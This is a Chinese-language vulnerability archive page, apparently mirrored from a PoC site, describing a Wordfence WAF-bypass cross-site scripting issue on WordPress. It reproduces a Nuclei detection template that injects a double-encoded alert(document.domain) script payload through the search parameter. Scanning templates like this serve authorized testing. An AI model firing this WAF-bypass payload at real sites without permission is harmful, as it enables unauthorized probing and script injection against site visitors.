---
title: 'wordpress-wordfence-waf-bypass-xss: Wordpress Wordfence - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: Wordpress Wordfence
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-wordfence-waf-bypass-xss.yaml
biupoc_url: https://poc.biu.life/ti/d2B5DY4REb8hzqJlW3m59V6SX9m8pyfKDI_jKPSo_y5Y6DhCOqUXIuFe1epimjIySyz4KODNOmXhsyxhqzPCxsBkTHmklw1ovN4MIuhIoW5GZBsdN1k
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/1296
- https://www.edgescan.com/popular-wordpress-waf-bypass-zeroday-discovered-by-edgescan/
- https://github.com/gprime31/WAF-bypass-xss-payloads/blob/master/WordFence%20xss%20payloads
- https://docs.escape.tech/documentation/platform/vulnerabilities/wordpress_wordfence_waf_bypass_xss/
- https://nvd.nist.gov/vuln/detail/CVE-2019-9669
- https://dock12.sorint.com/post/an-unpredictable-xss-story/
- https://vexatioustendencies.com/wordfence-v5-2-3-2-stored-xss-insufficient-logging-throttle-bypass-exploit-detection-bypass/
- https://www.wordfence.com/learn/how-to-prevent-cross-site-scripting-attacks/
- https://www.wordfence.com/blog/2022/09/cross-site-scripting-the-real-wordpress-supervillain/
- https://patchstack.com/database/wordpress/plugin/wordfence/vulnerability/wordpress-wordfence-security-firewall-malware-scan-plugin-7-6-0-authenticated-stored-cross-site-scripting-xss-vulnerability
---

# wordpress-wordfence-waf-bypass-xss: Wordpress Wordfence - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d2B5DY4REb8hzqJlW3m59V6SX9m8pyfKDI_jKPSo_y5Y6DhCOqUXIuFe1epimjIySyz4KODNOmXhsyxhqzPCxsBkTHmklw1ovN4MIuhIoW5GZBsdN1k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Wordpress Wordfence
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wordpress Wordfence is vulnerable to cross-site scripting.

## PoC

```yaml
id: wordpress-wordfence-waf-bypass-xss

info:
  name: Wordpress Wordfence - Cross-Site Scripting
  author: hackergautam
  severity: medium
  description: Wordpress Wordfence is vulnerable to cross-site scripting.
  reference:
    - https://twitter.com/naglinagli/status/1382082473744564226
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: wordpress,wordfence,xss,bypass,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?s=ax6zt%2522%253e%253cscript%253ealert%2528document.domain%2529%253c%252fscript%253ey6uu6"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - <script>alert(document.domain)</script>
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022009e4bc9299d4cc11a6d5e5426ec7e4384c1670868e8cd0f7d0be1326c3b407f8022100b72c73f9ba9d8d7944d4ab93b7fddec21c96149dd0e1f2eb3b8abc30968b3a37:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-wordfence-waf-bypass-xss-wordpress-wordfence-cross-site-scripting.yaml`](../../pocs/2025/2025_wordpress-wordfence-waf-bypass-xss-wordpress-wordfence-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-wordfence-waf-bypass-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1296
- https://www.edgescan.com/popular-wordpress-waf-bypass-zeroday-discovered-by-edgescan/
- https://github.com/gprime31/WAF-bypass-xss-payloads/blob/master/WordFence%20xss%20payloads
- https://docs.escape.tech/documentation/platform/vulnerabilities/wordpress_wordfence_waf_bypass_xss/
- https://nvd.nist.gov/vuln/detail/CVE-2019-9669
- https://dock12.sorint.com/post/an-unpredictable-xss-story/
- https://vexatioustendencies.com/wordfence-v5-2-3-2-stored-xss-insufficient-logging-throttle-bypass-exploit-detection-bypass/
- https://www.wordfence.com/learn/how-to-prevent-cross-site-scripting-attacks/
- https://www.wordfence.com/blog/2022/09/cross-site-scripting-the-real-wordpress-supervillain/
- https://patchstack.com/database/wordpress/plugin/wordfence/vulnerability/wordpress-wordfence-security-firewall-malware-scan-plugin-7-6-0-authenticated-stored-cross-site-scripting-xss-vulnerability
